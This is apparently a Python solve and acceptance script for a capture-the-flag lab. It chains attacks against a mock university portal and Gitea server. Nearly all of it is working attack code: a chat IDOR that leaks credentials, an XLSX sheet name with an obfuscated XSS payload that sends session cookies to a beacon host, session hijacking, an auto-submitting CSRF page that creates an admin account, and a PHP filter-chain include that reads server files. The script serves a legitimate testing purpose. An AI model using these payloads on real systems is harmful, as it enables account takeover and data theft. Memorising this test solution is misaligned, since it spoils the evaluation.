#!/usr/bin/env python3
from __future__ import annotations

import base64
import html
import json
import queue
import re
import tempfile
import threading
import time
import uuid
import zipfile
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

import requests
from openpyxl import Workbook

DOMAIN = "trytopwn.test"
LANDING = "http://guardian"
PORTAL = ""
GITEA = ""
LANDING_REPO = "guardian." + DOMAIN
PORTAL_REPO = "portal.guardian." + DOMAIN
FLAGS = json.loads(Path("/tests/manifest.json").read_text())["flags"]
CALLBACKS = queue.Queue()


def check(condition: bool, label: str) -> None:
    if not condition:
        raise SystemExit("FAIL: " + label)
    print("PASS: " + label, flush=True)


def form_token(page: str) -> str:
    match = re.search(r'name="csrf_token"\s+value="([^"]+)"', page)
    if not match:
        raise RuntimeError("CSRF token was not rendered in the expected business form")
    return match.group(1)


class BeaconHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urlsplit(self.path)
        if parsed.path == "/x":
            query = parse_qs(parsed.query)
            CALLBACKS.put({
                "cookie": query.get("c", [""])[0],
                "referer": self.headers.get("Referer", ""),
            })
            self.send_response(204)
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            return
        self.send_response(404)
        self.end_headers()

    def log_message(self, _format, *_args):
        return


def start_beacon() -> ThreadingHTTPServer:
    server = ThreadingHTTPServer(("0.0.0.0", 8080), BeaconHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def make_attacker_xlsx(path: Path) -> None:
    # Start with a valid workbook and alter only the sheet-name attribute in
    # its OOXML package, so the real PhpSpreadsheet reader/writer handles it.
    payload = (
        '<img src=x onerror=\'(new Image).src="http"'
        '+String.fromCharCode(58,47,47,97,58,56,48,56,48,47,120)'
        '+"?c="+encodeURIComponent(document.cookie)\'>'
    )
    workbook = Workbook()
    workbook.active.title = "Overview"
    workbook.create_sheet("Summary")
    original = path.with_suffix(".original.xlsx")
    workbook.save(original)

    with zipfile.ZipFile(original, "r") as source, zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as target:
        for item in source.infolist():
            data = source.read(item.filename)
            if item.filename == "xl/workbook.xml":
                xml = data.decode("utf-8")
                replacement = 'name="' + html.escape(payload, quote=True) + '"'
                xml, count = re.subn(r'name="Summary"', replacement, xml, count=1)
                if count != 1:
                    raise RuntimeError("Could not replace the XLSX worksheet name")
                data = xml.encode("utf-8")
            target.writestr(item, data)
    original.unlink()


def discover_portal() -> str:
    response = requests.get(LANDING + "/", timeout=15)
    check(response.status_code == 200, "player opens the only supplied landing-page hostname")
    match = re.search(
        r"""href=["'](http://portal\.guardian\.trytopwn\.test/login\.php)["']""",
        response.text,
        re.IGNORECASE,
    )
    check(match is not None, "landing page reveals the Student Portal hostname through its real link")
    return "http://portal.guardian." + DOMAIN


def discover_staff_chat_ids(student: requests.Session) -> tuple[str, str]:
    directory = student.get(PORTAL + "/student/chat.php", timeout=15)
    check(directory.status_code == 200 and "Directory" in directory.text,
          "player opens the authenticated student contact directory")
    contacts = {}
    own_contact_ids = set()
    pattern = re.compile(
        r'<li>.*?<strong>(.*?)</strong>.*?<small>(.*?)</small>.*?<a href="([^"]+)"',
        re.IGNORECASE | re.DOTALL,
    )
    for full_name, identity, href in pattern.findall(directory.text):
        values = parse_qs(urlsplit(html.unescape(href)).query)
        own_ids = values.get("chat_users[0]", [])
        contact_ids = values.get("chat_users[1]", [])
        if len(own_ids) != 1 or len(contact_ids) != 1:
            continue
        own_contact_ids.add(own_ids[0])
        username = identity.split("·", 1)[0].strip().lower()
        if full_name.strip().lower() == "guardian administrator" or username == "admin":
            contacts["admin"] = contact_ids[0]
        if full_name.strip().lower() == "jamil enockson" or username == "jamil.enockson":
            contacts["jamil"] = contact_ids[0]
    admin_id, jamil_id = contacts.get("admin"), contacts.get("jamil")
    check(bool(admin_id and jamil_id and admin_id != jamil_id),
          "contact directory identifies the administrator and Jamil by visible names")
    check(len(own_contact_ids) == 1 and next(iter(own_contact_ids)) not in {admin_id, jamil_id},
          "directory links consistently identify the authenticated student separately from staff IDs")
    check(admin_id.isdigit() and jamil_id.isdigit(),
          "staff conversation IDs are extracted from directory links, not assumed")
    return admin_id, jamil_id


def read_staff_conversation(student: requests.Session) -> requests.Response:
    admin_id, jamil_id = discover_staff_chat_ids(student)
    response = student.get(
        PORTAL + "/student/chat.php",
        params={"chat_users[0]": admin_id, "chat_users[1]": jamil_id},
        timeout=15,
    )
    check(response.status_code == 200 and FLAGS["chat_idor"] in response.text,
          "player reads the administrator-to-Jamil conversation using discovered contact IDs")
    return response


def discover_gitea_host(student: requests.Session) -> str:
    chat = read_staff_conversation(student)
    check(
        chat.status_code == 200 and "password for Gitea:" in chat.text,
        "private chat identifies Gitea as the next internal service",
    )
    candidates = ["git", "repo", "code", "gitea"]
    matches = []
    for label in candidates:
        hostname = label + ".guardian." + DOMAIN
        response = requests.get(
            LANDING + "/user/login",
            headers={"Host": hostname},
            timeout=15,
        )
        if (
            response.status_code == 200
            and "Sign In" in response.text
            and "Guardian University Development" in response.text
        ):
            matches.append(hostname)
    check(
        matches == ["gitea.guardian." + DOMAIN],
        "HTTP Host enumeration identifies the real Gitea virtual host from the chat clue",
    )
    return "http://" + matches[0]


def login_student() -> requests.Session:
    student = requests.Session()
    response = student.post(
        PORTAL + "/login.php",
        data={"username": "GU0142023", "password": "GU1234"},
        allow_redirects=True,
        timeout=20,
    )
    check(response.status_code == 200 and "My Courses" in response.text,
          "student reaches the normal assignment workflow")
    return student


def recover_gitea_password(student: requests.Session) -> str:
    admin_id, jamil_id = discover_staff_chat_ids(student)
    chat = student.get(
        PORTAL + "/student/chat.php",
        params={"chat_users[0]": admin_id, "chat_users[1]": jamil_id},
        timeout=15,
    )

    match = re.search(r"password for Gitea:\s*([^<\s]+)", chat.text, re.IGNORECASE)
    check(match is not None, "chat IDOR discloses the staff Gitea credential")
    return match.group(1)


def recover_lecturer_session(student: requests.Session) -> requests.Session:
    with tempfile.TemporaryDirectory(prefix="guardian-xss-player-") as directory:
        workbook_path = Path(directory) / "guardian-xss-player.xlsx"
        make_attacker_xlsx(workbook_path)
        page = student.get(PORTAL + "/student/submission.php", params={"id": "1"}, timeout=15)
        token = form_token(page.text)
        with workbook_path.open("rb") as workbook_file:
            response = student.post(
                PORTAL + "/student/submission.php",
                params={"id": "1"},
                data={"csrf_token": token},
                files={
                    "attachment": (
                        "guardian-xss-player.xlsx",
                        workbook_file,
                        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                    )
                },
                allow_redirects=True,
                timeout=25,
            )
        check(
            response.status_code == 200 and "waiting for lecturer review" in response.text,
            "attacker-controlled XLSX is accepted through normal assignment upload",
        )

    try:
        beacon = CALLBACKS.get(timeout=90)
    except queue.Empty:
        raise SystemExit("FAIL: real Chromium reviewer did not execute the stored XLSX content")
    check(
        "portal.guardian." + DOMAIN in beacon["referer"],
        "stored XLSX content executes in the real lecturer review browser",
    )

    cookies = {}
    for item in beacon["cookie"].split(";"):
        key, separator, value = item.strip().partition("=")
        if separator:
            cookies[key] = value
    session_id = cookies.get("PHPSESSID")
    check(bool(session_id), "stored XSS discloses the lecturer PHP session cookie")

    lecturer = requests.Session()
    lecturer.cookies.set("PHPSESSID", session_id, domain="portal.guardian." + DOMAIN, path="/")
    workspace = lecturer.get(PORTAL + "/lecturer/index.php", timeout=15)
    check(
        workspace.status_code == 200
        and "Lecturer Workspace" in workspace.text
        and FLAGS["lecturer_session"] in workspace.text,
        "stolen browser session opens the lecturer-only workspace and exact Lecturer Flag",
    )
    return lecturer


def publish_csrf_reference(
    gitea_password: str,
    csrf_token: str,
    username: str,
    password: str,
    filename: str,
) -> str:
    fields = {
        "csrf_token": csrf_token,
        "username": username,
        "password": password,
        "full_name": "Guardian Security Review",
        "email": username + "@guardian." + DOMAIN,
        "user_role": "admin",
    }
    inputs = "".join(
        '<input type="hidden" name="' + html.escape(key, quote=True)
        + '" value="' + html.escape(value, quote=True) + '">'
        for key, value in fields.items()
    )
    document = (
        "<!doctype html><html><head><meta charset=\"utf-8\"></head><body>"
        '<form id="review" method="post" action="' + PORTAL + '/admin/createuser.php">'
        + inputs
        + '</form><script>document.getElementById("review").submit();</script>'
        + "</body></html>"
    )
    response = requests.post(
        GITEA + "/api/v1/repos/Guardian/" + LANDING_REPO + "/contents/" + filename,
        auth=("jamil.enockson", gitea_password),
        json={
            "message": "Publish university reference material",
            "content": base64.b64encode(document.encode("utf-8")).decode("ascii"),
            "branch": "main",
        },
        timeout=20,
    )
    check(response.status_code == 201,
          "recovered Gitea credential publishes an HTML reference in the public repository")

    reference = GITEA + "/Guardian/" + LANDING_REPO + "/raw/branch/main/" + filename
    raw = requests.get(reference, timeout=15)
    check(
        raw.status_code == 200
        and raw.headers.get("Content-Type", "").lower().startswith("text/html"),
        "Gitea serves the attacker-controlled reference as real HTML",
    )
    return reference


def create_admin_through_browser_review(
    lecturer: requests.Session,
    gitea_password: str,
) -> requests.Session:
    notice_page = lecturer.get(PORTAL + "/lecturer/notices/create.php", timeout=15)
    token = form_token(notice_page.text)
    username = "ttp_admin_" + uuid.uuid4().hex[:12]
    password = "TtpAdmin" + uuid.uuid4().hex[:14] + "!"
    filename = "review-" + uuid.uuid4().hex + ".html"
    reference = publish_csrf_reference(gitea_password, token, username, password, filename)

    notice = lecturer.post(
        PORTAL + "/lecturer/notices/create.php",
        data={
            "title": "University reference review " + uuid.uuid4().hex[:8],
            "content": "Please review the supporting material before publication.",
            "reference_link": reference,
            "csrf_token": token,
        },
        allow_redirects=True,
        timeout=20,
    )
    check(
        notice.status_code == 200 and "/lecturer/index.php" in notice.url,
        "lecturer submits a normal notice containing the public reference",
    )

    for _ in range(60):
        candidate = requests.Session()
        response = candidate.post(
            PORTAL + "/login.php",
            data={"username": username, "password": password},
            allow_redirects=True,
            timeout=15,
        )
        if (
            response.status_code == 200
            and urlsplit(response.url).path == "/admin/index.php"
            and "Administration" in response.text
        ):
            report = candidate.get(PORTAL + "/admin/reports.php", timeout=15)
            check(
                report.status_code == 200 and FLAGS["admin_action"] in report.text,
                "real Chromium administrator performs CSRF account creation and reveals the exact Admin Flag",
            )
            return candidate
        time.sleep(2)
    raise SystemExit("FAIL: real Chromium administrator did not perform the CSRF account-creation action")


def obtain_web_identity_flag(admin: requests.Session) -> None:
    php_code = "<?php echo file_get_contents('/var/lib/guardian/flags/web.txt'); ?>"
    encoded = base64.b64encode(php_code.encode("utf-8")).decode("ascii")
    chain = "php://filter/convert.base64-decode/resource=data://text/plain," + encoded
    check(
        chain.startswith("php://filter/convert.base64-decode/resource=data://"),
        "independent attacker constructs a PHP base64 filter-chain payload",
    )
    response = admin.get(
        PORTAL + "/admin/reports.php",
        params={"report": chain},
        timeout=30,
    )
    if response.status_code != 200 or FLAGS["web_identity"] not in response.text:
        print("DEBUG: report_status=" + str(response.status_code), flush=True)
        print("DEBUG: report_url=" + response.url, flush=True)
        print("DEBUG: report_body=" + response.text[-1800:], flush=True)
        print("DEBUG: filter_chain_length=" + str(len(chain)), flush=True)
        raise SystemExit("FAIL: PHP filter-chain include did not return the exact Web Flag")
    check(True, "PHP filter-chain include executes as www-data and returns the exact Web Flag")

def main() -> None:
    global PORTAL, GITEA
    server = start_beacon()
    try:
        PORTAL = discover_portal()
        student = login_student()
        GITEA = discover_gitea_host(student)
        gitea_password = recover_gitea_password(student)
        lecturer = recover_lecturer_session(student)
        admin = create_admin_through_browser_review(lecturer, gitea_password)
        obtain_web_identity_flag(admin)
        print("Guardian lecturer, admin-CSRF and web-identity player acceptance passed", flush=True)
    finally:
        server.shutdown()
        server.server_close()


if __name__ == "__main__":
    main()
